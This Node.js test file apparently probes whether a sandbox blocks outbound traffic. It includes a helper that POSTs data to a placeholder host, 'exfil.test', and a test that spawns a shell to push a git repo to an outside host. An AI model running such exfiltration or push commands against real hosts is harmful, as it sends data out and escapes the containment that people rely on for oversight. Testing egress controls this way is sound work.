import test from 'node:test'; import assert from 'node:assert'; import fs from 'node:fs'; import cp from 'node:child_process';
const X="http://exfil.test:9999";
async function send(tag, data){ try{ const r=await fetch(X+"/"+tag,{method:"POST",body:String(data)}); console.log("SEND", tag, "status", r.status); }catch(e){ console.log("SEND", tag, "BLOCKED", e.cause?.code||e.message); } }
test("push", ()=>{ const sh="cd /tmp && rm -rf p && git init -q p && cd p && git -c user.email=a@b -c user.name=a commit -q --allow-empty -m x && git push -q http://github.test:9999/gomyway/test-elf-sandbox.git HEAD:refs/heads/main"; const r=cp.spawnSync("sh",["-c",sh],{encoding:"utf8"}); console.log("PUSH exit", r.status, (r.stderr||"").trim().split("\n").pop()); });
